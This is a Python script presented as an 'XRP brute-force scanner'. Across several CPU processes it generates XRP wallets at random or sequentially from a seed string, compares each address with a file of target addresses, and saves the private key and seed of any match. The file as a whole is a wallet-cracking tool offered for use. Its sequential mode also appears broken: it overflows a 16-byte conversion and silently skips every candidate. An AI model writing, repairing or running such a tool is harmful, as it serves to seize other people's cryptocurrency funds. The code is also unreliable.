import os
import sys
import time
import hashlib
import multiprocessing
from datetime import datetime
from xrpl.wallet import Wallet
from xrpl.core.keypairs import derive_classic_address, derive_keypair
from xrpl.core.addresscodec import encode_seed
from xrpl.constants import CryptoAlgorithm

def load_target_addresses(filename):
    with open(filename, 'r') as f:
        return set(line.strip() for line in f if line.strip())

def save_match(address, private_key, seed=None):
    timestamp = datetime.utcnow().strftime("%Y%m%d_%H%M%S_%f")
    filename = f"match_{address}_{timestamp}.txt"
    with open(filename, 'w') as f:
        f.write(f"🎯 MATCH FOUND!\nAddress: {address}\nPrivate Key: {private_key}\n")
        if seed:
            f.write(f"Seed: {seed}\n")
    print(f"\n🛑 MATCH FOUND! Address: {address}\n📝 Saved to {filename}\n")

def wallet_from_int_seed(seed_int):
    try:
        seed_bytes = seed_int.to_bytes(16, byteorder='big')
        xrpl_seed = encode_seed(seed_bytes, CryptoAlgorithm.SECP256K1)
        wallet = Wallet(seed=xrpl_seed, sequence=0)
        return xrpl_seed, wallet.private_key, wallet.classic_address
    except Exception:
        return None, None, None

def random_worker(targets, total_scanned, matches_found, stop_flag, status_queue):
    last_status_time = time.time()
    while not stop_flag.value:
        wallet = Wallet.create()
        address = wallet.classic_address
        with total_scanned.get_lock():
            total_scanned.value += 1
        if address in targets:
            with matches_found.get_lock():
                matches_found.value += 1
            save_match(address, wallet.private_key, wallet.seed)
        now = time.time()
        if status_queue and now - last_status_time > 45:
            status_queue.put(("random", wallet.seed, wallet.private_key, wallet.classic_address))
            last_status_time = now

def sequential_worker(targets, total_scanned, matches_found, stop_flag, start_int, step, status_queue):
    seed_int = start_int
    last_status_time = time.time()
    while not stop_flag.value:
        seed, privkey, address = wallet_from_int_seed(seed_int)
        seed_int += step
        if not address:
            continue
        with total_scanned.get_lock():
            total_scanned.value += 1
        if address in targets:
            with matches_found.get_lock():
                matches_found.value += 1
            save_match(address, privkey, seed)
        now = time.time()
        if status_queue and now - last_status_time > 45:
            status_queue.put(("sequential", seed, privkey, address))
            last_status_time = now

def stats_printer(total_scanned, matches_found, stop_flag, status_queue):
    last_total = 0
    last_time = time.time()
    while not stop_flag.value:
        time.sleep(1)
        now = time.time()
        with total_scanned.get_lock():
            total = total_scanned.value
        with matches_found.get_lock():
            matches = matches_found.value
        speed = (total - last_total) / (now - last_time) if now > last_time else 0
        print(f"⏱️ Total Scanned: {total} | Keys/sec: {speed:.2f} | Matches: {matches}", end='\r', flush=True)
        last_total = total
        last_time = now
        while not status_queue.empty():
            worker_type, seed, privkey, address = status_queue.get()
            print(f"\n🔍 Status Update ({worker_type} worker):")
            print(f"🌱 Seed: {seed}")
            print(f"🔑 Private Key: {privkey}")
            print(f"🏠 Address: {address}\n")
    print()

def main():
    print(" ")
    print("===============================================")
    print("XRP VULTURE - XRP BRUTE-FORCE SCANNER")
    print("2024 by MΔBUSΞ")
    print("===============================================")
    print("1 Random mode ")
    print("2 Sequential mode")
    print("3 Hybrid mode")
    print(" ")
    mode = input("Select mode (1, 2, or 3): ").strip()
    target_file = input("📂 Enter path to target address file: ").strip()
    if not os.path.isfile(target_file):
        print("❌ File not found.")
        sys.exit(1)

    targets_set = load_target_addresses(target_file)
    print(f"✅ Loaded {len(targets_set)} target addresses.\n")

    num_cpus = multiprocessing.cpu_count()
    print(f"⚙️ Using {num_cpus} CPU cores.\n")

    manager = multiprocessing.Manager()
    total_scanned = multiprocessing.Value('L', 0)
    matches_found = multiprocessing.Value('L', 0)
    stop_flag = multiprocessing.Value('b', False)
    status_queue = manager.Queue()

    start_seed_int = None
    if mode in ("2", "3"):
        seed_input = input("🔑 Enter starting seed string for sequential scan: ").strip()
        start_seed_int = int.from_bytes(hashlib.sha256(seed_input.encode()).digest(), 'big')

    processes = []

    try:
        stats_process = multiprocessing.Process(
            target=stats_printer,
            args=(total_scanned, matches_found, stop_flag, status_queue),
            daemon=True
        )
        stats_process.start()
        processes.append(stats_process)

        if mode == "1":
            for _ in range(num_cpus):
                p = multiprocessing.Process(
                    target=random_worker,
                    args=(targets_set, total_scanned, matches_found, stop_flag, status_queue)
                )
                p.start()
                processes.append(p)

        elif mode == "2":
            for i in range(num_cpus):
                p = multiprocessing.Process(
                    target=sequential_worker,
                    args=(targets_set, total_scanned, matches_found, stop_flag,
                          start_seed_int + i, num_cpus, status_queue)
                )
                p.start()
                processes.append(p)

        elif mode == "3":
            half = num_cpus // 2
            for _ in range(num_cpus - half):
                p = multiprocessing.Process(
                    target=random_worker,
                    args=(targets_set, total_scanned, matches_found, stop_flag, status_queue)
                )
                p.start()
                processes.append(p)
            for i in range(half):
                p = multiprocessing.Process(
                    target=sequential_worker,
                    args=(targets_set, total_scanned, matches_found, stop_flag,
                          start_seed_int + i, half, status_queue)
                )
                p.start()
                processes.append(p)
        else:
            print("❌ Invalid mode selected.")
            stop_flag.value = True
            sys.exit(1)

        while True:
            time.sleep(0.5)

    except KeyboardInterrupt:
        print("\n🛑 Stopping all processes...")
        stop_flag.value = True
        for p in processes:
            p.terminate()
            p.join(timeout=2)
        print("\n✅ Scanner stopped.")

if __name__ == "__main__":
    main()
